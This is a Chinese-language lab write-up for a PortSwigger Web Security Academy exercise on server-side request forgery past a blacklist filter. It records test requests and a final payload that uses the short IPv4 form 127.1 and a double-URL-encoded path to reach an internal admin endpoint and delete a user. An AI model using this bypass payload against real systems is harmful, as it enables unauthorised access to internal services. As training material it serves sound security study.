🎯 1. 漏洞概述
服务端库存查询接口接收客户端传入的 stockApi 参数并由后端服务器发起 HTTP 请求。后端仅通过字符串黑名单匹配过滤敏感主机名与路径（如 127.0.0.1、localhost、admin），但字符串校验逻辑与底层 URL/IP 解析器的语义不一致，导致攻击者可利用 IPv4 非规范表示绕过主机黑名单、利用双重 URL 编码绕过路径黑名单，最终以服务器身份访问内网管理接口并删除用户 carlos。

🛠️ 2. 复现环境
靶场地址: PortSwigger Web Security Academy - SSRF with blacklist-based input filter

防御机制: 字符串黑名单过滤（拦截回环主机名 127.0.0.1/localhost 及敏感路径 /admin）

测试工具: Burp Suite（Proxy / Repeater）、浏览器、Python（socket / urllib.parse 验证）

🔍 3. 攻击面发现与测试过程
3.1 寻找输入点
正常业务流：任意商品详情页点击 Check stock，前端向 POST /product/stock 提交表单参数 stockApi，后端根据该 URL 请求库存系统。
抓包确认 stockApi 被后端作为 URL 直接发起服务端请求，属于典型 SSRF 输入点。

3.2 基线测试（测试防御机制）
发送 stockApi=http://127.0.0.1/ -> 返回 400 Bad Request（"Invalid URL"，确认存在主机黑名单/非法地址校验）

发送 stockApi=http://127.1/ -> 返回 200 OK（确认点分短格式绕过主机名字符串匹配）

发送 stockApi=http://127.1/admin -> 再次返回 400 Bad Request（确认存在路径关键字黑名单，拦截 admin）

💥 4. 终极 Payload 与破局思路（核心加分项）
最终通关 Payload:

http
POST /product/stock HTTP/1.1
Host: <靶场域名>
Content-Type: application/x-www-form-urlencoded

stockApi=http://127.1/%2561dmin/delete?username=carlos
